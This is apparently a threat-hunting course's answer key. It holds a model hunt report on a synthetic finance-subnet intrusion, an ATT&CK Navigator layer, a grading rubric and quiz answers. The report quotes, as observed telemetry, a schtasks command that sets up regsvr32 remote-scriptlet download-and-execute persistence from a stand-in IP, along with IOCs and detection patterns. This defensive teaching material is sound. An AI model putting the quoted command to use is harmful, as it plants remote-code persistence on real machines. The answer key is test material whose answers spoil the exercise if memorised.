# Answers: Communication and Reporting for Threat Hunters

Course: TH-200, Module 03

These are worked solutions for the lab in `../lab/`. The centerpiece is a **model
hunt report** (Exercises 2-8) you can grade yours against. Writing is not
single-answer work: yours can differ in wording and still "meet" the rubric. What
must match is the ATT&CK mapping, the confidence calls, the TLP handling, and the
false-positive exclusion.

---

## Exercise 1 — TLP marking

- **Full report:** `TLP:AMBER`. The report is built on a `TLP:AMBER` tip, so it
  inherits that marking — you cannot make it looser. `TLP:AMBER` permits sharing
  within your organization **and its clients** on a need-to-know basis, so sharing
  with the internal SOC and the managed-service client is fine.
- **Public blog paste:** **Not allowed as-is.** A public blog is `TLP:CLEAR`
  distribution; you cannot up-share `TLP:AMBER` content to the public. What would
  have to happen first: the source (or an owner with authority over the intel)
  would have to re-mark/sanitize the content to `TLP:CLEAR` — removing
  source-sensitive and org-identifying detail — before any public use.

Common mistake: assuming "it's just a summary" lowers the marking. Distribution
marking follows the *content's* most restrictive input, not its length.

---

## Model hunt report (Exercises 2-8)

> This is what a "meets/exceeds" submission looks like. Compare field by field.

---

# Threat Hunt Report — Finance-subnet persistence & DNS C2 (CRIMSON TARPON)

| | |
|---|---|
| Hunt ID | `HUNT-2026-018` |
| Date | `2026-11-19` |
| Author | `(analyst)` |
| TLP | `TLP:AMBER` — inherited from CTI-2026-204; share within org/clients, need-to-know; **not** public |
| Status | Final |
| Related cases | `IR-2026-061` (opened), `DET-2026-233` (detection ticket), `TEL-2026-044` (telemetry gap) |

## 1. Executive summary

**TLP:AMBER** — We hunted the finance workstation subnet for the attacker
persistence described in this week's "CRIMSON TARPON" ransomware advisory. We
found one compromised workstation, **FIN-WS-04**, with active attacker
persistence and confirmed, ongoing communication to an attacker-controlled server;
we assess **with high confidence** this is a live intrusion and have opened
incident **IR-2026-061**. A second workstation, FIN-WS-07, shows the same
attacker communication pattern but we have not yet confirmed how it was infected
— we are treating it as likely compromised. Given this advisory's history of
ransomware within days of this foothold, the business risk is high and
time-sensitive. **We need:** approval to isolate FIN-WS-04 and FIN-WS-07 from the
network now, and a decision on notifying the finance business owner.

## 2. Hypothesis

**H1:** A ransomware affiliate matching advisory **CTI-2026-204 "CRIMSON TARPON"**
(TLP:AMBER, 2026-11-15) has established scheduled-task persistence that launches a
signed-binary (regsvr32) remote-scriptlet downloader and beacons to a look-alike
CDN domain, on hosts in the finance subnet. Source: CTI-2026-204.

## 3. Scope

- **In scope:** finance workstation subnet `10.20.5.0/24` and file server
  `FIN-FS-01` (`10.20.5.10`).
- **Time window:** 2026-11-11 to 2026-11-18 (UTC).
- **Out of scope:** server subnet `10.20.6.0/24` and user web-browsing content —
  excluded to keep the hunt focused on the advisory's endpoint-persistence TTP.

## 4. Data sources

| Source | Coverage | Retention | Known gap |
|--------|----------|-----------|-----------|
| Sysmon (EID 1/3/10/22) | Whole subnet | 90 days | — |
| Windows Security 4624/4688 (+ cmdline) | Fleet | — | **No command-line auditing before 2026-11-10** — pre-10-Nov initial access would be invisible here |
| Zeek `dns.log` | Subnet egress | 30 days | — |

The data gap matters for the *non*-findings: we cannot assert when or how
FIN-WS-04 was first accessed, only when persistence was created (18 Nov).

## 5. Methodology

1. Derived IOCs/behaviors from CTI-2026-204: scheduled task masquerading as an
   updater, `regsvr32` with a remote `/i:` scriptlet, DNS beacon to a
   `*-msedge-update*` look-alike.
2. Searched Sysmon EID 1 for `schtasks /create` and for `regsvr32` with `/i:http`
   across the subnet and window.
3. Pivoted on each hit: parent process, user context, and EID 3 network to the
   downloader's destination.
4. Searched Sysmon EID 22 and Zeek `dns.log` for the look-alike domain pattern and
   analyzed query cadence (interval + jitter) to confirm beaconing.
5. Checked EID 10 process-access to `lsass.exe` on involved hosts.
6. Enriched with Windows Security 4624/4688 for logon context of `svc_backup`.
7. Triaged every `regsvr32` hit against known-good software to exclude benign use.

## 6. Findings

### F1 — Scheduled-task persistence via regsvr32 remote-scriptlet downloader
- **ATT&CK:** `T1053.005` (Scheduled Task), `T1218.010` (System Binary Proxy
  Execution: Regsvr32); `T1078` (Valid Accounts) for the service-account misuse.
- **Affected assets:** FIN-WS-04 (10.20.5.44), running as `svc_backup`.
- **Observed:** Sysmon EID 1, 2026-11-18 14:02:11Z —
  `schtasks /create /tn "MsEdgeUpdateX" /sc minute /mo 30 /f /tr "regsvr32.exe
  /s /n /u /i:http://198.51.100.77/u.sct scrobj.dll"` (parent `cmd.exe`, user
  `svc_backup`). The task runs at 14:30:04Z (EID 1, `regsvr32 ... /i:http...`)
  and makes an outbound TCP/80 connection to `198.51.100.77` (EID 3, 14:30:05Z).
- **Inferred:** Attacker persistence that downloads and executes a remote
  scriptlet; the task name masquerades as a Microsoft Edge updater. `svc_backup`
  has no legitimate reason to create tasks or run interactively on a workstation.
- **Confidence: HIGH** — multiple independent sources agree (persistence +
  downloader + outbound + abnormal account), no benign explanation survives.
- **Severity: HIGH.** **Route: IR (live).**

### F2 — DNS-based C2 beacon to look-alike domain
- **ATT&CK:** `T1071.004` (Application Layer Protocol: DNS); `T1572` (Protocol
  Tunneling) as a reasonable secondary mapping.
- **Affected assets:** FIN-WS-04 (10.20.5.44) — confirmed; FIN-WS-07 (10.20.5.47)
  — see F3.
- **Observed:** Sysmon EID 22 and Zeek `dns.log` — 112 lookups from 10.20.5.44 for
  `cdn-msedge-update.example-cdn.net` (-> 198.51.100.77), 2026-11-18
  14:33Z-23:50Z, ~300s interval, ~7s stddev. Domain is a look-alike on an
  unrelated base domain, matching the advisory's `*-msedge-update*` pattern; the
  querying process on FIN-WS-04 is `regsvr32.exe`.
- **Inferred:** Automated C2 beaconing (low-jitter fixed interval) over DNS.
- **Confidence: HIGH** (for FIN-WS-04) — beacon cadence + look-alike domain +
  attacker process + ties to F1.
- **Severity: HIGH.** **Route: IR (live) + Detection engineering.**

### F3 — Second host with matching beacon, infection vector unconfirmed
- **ATT&CK:** `T1071.004` (DNS C2).
- **Affected assets:** FIN-WS-07 (10.20.5.47), user `t.okafor`.
- **Observed:** 41 lookups for the same beacon domain, same cadence, 16:11Z-19:35Z.
  **No** `schtasks`/`regsvr32` process-create was seen on this host; the querying
  process logged is `svchost.exe`.
- **Inferred:** Likely a second infected host, but we have not identified the
  persistence mechanism or initial access on it.
- **Confidence: MODERATE** — the beacon match is strong, but a benign explanation
  for the DNS alone is not fully excluded and we lack corroborating process
  evidence. **Severity: HIGH if confirmed.** **Route: IR (scope expansion).**

### F4 — Process access to LSASS (possible credential theft)
- **ATT&CK:** `T1003.001` (OS Credential Dumping: LSASS Memory).
- **Affected assets:** FIN-WS-04 (10.20.5.44).
- **Observed:** Sysmon EID 10, 2026-11-18 15:07:22Z — `...\Temp\rs.tmp` opened
  `lsass.exe` with `GrantedAccess=0x1410`.
- **Inferred:** Possible credential dumping by the dropped tooling.
- **Confidence: MODERATE** — a single process-access event with a dump-capable
  access mask, but no dump file or exfil of credentials observed; some legitimate
  tools open LSASS. **Severity: HIGH if confirmed.** **Route: IR (collect & confirm).**

### Not a finding — benign regsvr32 on FIN-WS-02 (tuning note)
FIN-WS-02 ran `regsvr32 /s "...\Acme Updater\plugins\acmehook.dll"` at 2026-11-17
09:14:50Z. Parent is the **allow-listed, code-signed** `acmeupd.exe`; it loads a
**local** DLL with **no** `/i:` remote scriptlet and **no** outbound connection.
Excluded as benign. Recorded for detection engineering so the standing rule
allow-lists this updater.

## 7. ATT&CK coverage

| Technique ID | Name | Outcome | Note |
|--------------|------|---------|------|
| T1053.005 | Scheduled Task | **Found** | F1, FIN-WS-04 |
| T1218.010 | Regsvr32 | **Found** | F1, remote scriptlet |
| T1071.004 | DNS C2 | **Found** | F2/F3 |
| T1003.001 | LSASS Memory | **Found (moderate)** | F4, unconfirmed |
| T1078 | Valid Accounts | **Found** | svc_backup misuse |
| T1486 | Data Encrypted for Impact | **Hunted, not found** | advisory predicts ransomware; none observed in window |

## 8. Recommendations

1. **(IR — owner: IR on-call)** Isolate FIN-WS-04 and FIN-WS-07 immediately;
   investigate under IR-2026-061. Reset `svc_backup` credentials and audit its use
   across file servers. Treat the DNS gap: block/resolve-sinkhole
   `cdn-msedge-update.example-cdn.net` and `198.51.100.77` at egress.
2. **(Detection engineering — owner: DE team) DET-2026-233.** Alert on
   `regsvr32.exe` with an `/i:http`/`/i:https` argument (Sysmon EID 1
   `CommandLine`) — the behavioral invariant, not the task name. Allow-list the
   Acme Updater (`acmeupd.exe` parent, local DLL, no `/i:`). Add a DNS-beacon
   analytic: repeated low-jitter lookups to a newly-seen domain. Validation data:
   the FIN-WS-04 events above.
3. **(Telemetry engineering — owner: logging team) TEL-2026-044.** Command-line
   auditing was off before 2026-11-10; backfill is impossible. Confirm it is now
   on fleet-wide and alert if it is disabled, so initial-access is testable next
   time.
4. **(Hunt backlog)** Re-hunt the subnet for the predicted ransomware/impact stage
   (T1486) and for lateral movement from FIN-FS-01, where `svc_backup` originated.

## 9. Appendix

- **IOCs:** domain `cdn-msedge-update.example-cdn.net`; IP `198.51.100.77`;
  scheduled task name `MsEdgeUpdateX`; file `%TEMP%\rs.tmp`; command pattern
  `regsvr32 ... /i:http...`.
- **Data-gap register:** no cmdline auditing before 2026-11-10 (→ TEL-2026-044);
  FIN-WS-07 persistence mechanism not captured.
- **Reusable queries:** `schtasks /create` by non-admin/service accounts;
  `regsvr32` with `/i:`; DNS cadence analysis for look-alike domains.

---

## Model ATT&CK Navigator layer (Exercise 5)

```json
{
  "name": "HUNT-2026-018 coverage",
  "versions": { "attack": "15", "navigator": "5.0.0", "layer": "4.5" },
  "domain": "enterprise-attack",
  "description": "3=found, 2=hunted-not-found, 1=data-gap. HUNT-2026-018 (synthetic).",
  "techniques": [
    { "techniqueID": "T1053.005", "score": 3, "comment": "F1 FIN-WS-04 persistence", "enabled": true },
    { "techniqueID": "T1218.010", "score": 3, "comment": "F1 regsvr32 remote scriptlet", "enabled": true },
    { "techniqueID": "T1071.004", "score": 3, "comment": "F2/F3 DNS beacon", "enabled": true },
    { "techniqueID": "T1003.001", "score": 3, "comment": "F4 LSASS access (moderate conf)", "enabled": true },
    { "techniqueID": "T1078",     "score": 3, "comment": "svc_backup misuse", "enabled": true },
    { "techniqueID": "T1486",     "score": 2, "comment": "hunted, not found in window", "enabled": true }
  ],
  "legendItems": [
    { "label": "3 found", "color": "#e60d0d" },
    { "label": "2 hunted-not-found", "color": "#8ec843" },
    { "label": "1 data-gap", "color": "#fff3b0" }
  ]
}
```

Note: a technique that was *found* but at moderate confidence (T1003.001) still
scores 3 (found) in coverage — coverage is "did we look / did we see it," which is
separate from confidence. Record the confidence in the comment and in §6.

## Rubric application (Exercise 8)

| Row | Where the model report earns it |
|-----|---------------------------------|
| R1 completeness | All 9 sections + appendix with IOCs, gap register, queries |
| R2 exec summary | §1: conclusion-first, decision ask, own TLP, no IDs |
| R3 hypothesis/scope | §2/§3: falsifiable, sourced, bounded, out-of-scope stated |
| R4 evidence/inference | §6: every finding quotes telemetry then infers separately |
| R5 ATT&CK | Correct sub-technique IDs; T1486 only as hunted-not-found |
| R6 confidence | High/Moderate used with justification; F4 not inflated |
| R7 TLP | Marked AMBER, exec summary separately marked, not public |
| R8 layer | §7 table + JSON match; includes hunted-not-found tile |
| R9 hand-off | §8: IR + DE (invariant + FP) + telemetry ticket, owners named |
| R10 FP discipline | FIN-WS-02 excluded with reason, kept as tuning note |

Most common ways a submission falls to "below":
- Calling F4 (LSASS) **high** confidence — it is a single signal.
- Mapping the whole thing to **T1486** because the tip mentions ransomware;
  ransomware was *not observed*, so T1486 is hunted-not-found only.
- Reporting FIN-WS-02 as a finding (benign allow-listed updater).
- Writing "FIN-WS-07 is compromised" at high confidence with no process evidence.
- Up-sharing: producing a public/TLP:CLEAR version without re-marking.

---

## Self-check quiz

1. A tip arrives `TLP:AMBER+STRICT`. Can your hunt report that relies on it be
   shared with a managed-service client? Why or why not?
2. What is the difference between TLP, confidence, and severity?
3. You looked for scheduled-task persistence across the subnet and found none, with
   full telemetry. Is that a finding, a coverage result, or nothing? How do you
   report it?
4. Why is `regsvr32 /i:http...` mapped to T1218.010 and not to whatever the
   downloaded payload ultimately does?
5. Give the confidence level and a one-line justification for the LSASS
   process-access event (F4), and say why it is not "high."
6. The advisory predicts ransomware. A reviewer asks why your report does not list
   T1486 (Data Encrypted for Impact) as a finding. What do you answer?
7. Name the behavioral invariant a detection for F1 should key on, and one
   false-positive source you would hand to detection engineering.
8. Your dwell-time metric dropped from 21 to 9 days this quarter. Give one reason
   that number could be misleading to leadership.
9. Which finding(s) route to IR, which to detection engineering, and which produces
   a telemetry-gap ticket?
10. Write the one-sentence executive-summary opening for this hunt (conclusion
    first, no ATT&CK IDs).

### Answers

1. **No** (not as-is). `AMBER+STRICT` means your organization only — not clients or
   third parties. The report inherits the most restrictive input marking; you
   cannot up-share to a client.
2. **TLP** = who may receive it (distribution). **Confidence** = how sure you are
   the finding is true. **Severity** = how bad the impact is if it is true. Three
   independent axes.
3. A **coverage result** — "hunted, not found." Report it in the coverage section /
   Navigator layer (score 2) with the scope and data source, as a documented
   assurance. It is not a finding and not nothing.
4. ATT&CK maps **observed behavior**, not predicted intent. We observed the
   signed-binary proxy execution (regsvr32 loading a remote scriptlet); we did not
   observe the final payload, so we map what the telemetry shows.
5. **Moderate.** A single EID 10 process-access to LSASS with a dump-capable mask,
   but no dump file, no credential exfil, and some legitimate tools open LSASS — a
   benign explanation is not fully excluded, so not high.
6. Ransomware/encryption was **not observed** in the hunt window — the advisory
   *predicts* it. We map observed behavior, so T1486 is recorded as
   **hunted-not-found** coverage (and a backlog re-hunt), not a finding.
7. Invariant: `regsvr32.exe` with an `/i:http`/`/i:https` argument (remote
   scriptlet load) — not the randomizable task name. FP source to hand over: the
   allow-listed Acme Updater (`acmeupd.exe` loading a local DLL, no `/i:`).
8. You can only measure dwell time for intrusions you **eventually found**; it says
   nothing about still-undetected ones, and a small sample (one or two cases) makes
   the average volatile. Report it as a trend with sample size, not a headline.
9. **IR:** F1, F2, F3, F4 (live/suspected compromise). **Detection engineering:**
   F2 (DNS beacon analytic) and the F1 regsvr32 behavior + the FIN-WS-02 allow-list
   tuning note. **Telemetry-gap ticket:** the pre-10-Nov command-line auditing gap.
10. Example: "We found one finance workstation under active attacker control that
    is communicating with an attacker server, and we have opened an incident and
    need approval to isolate it now."
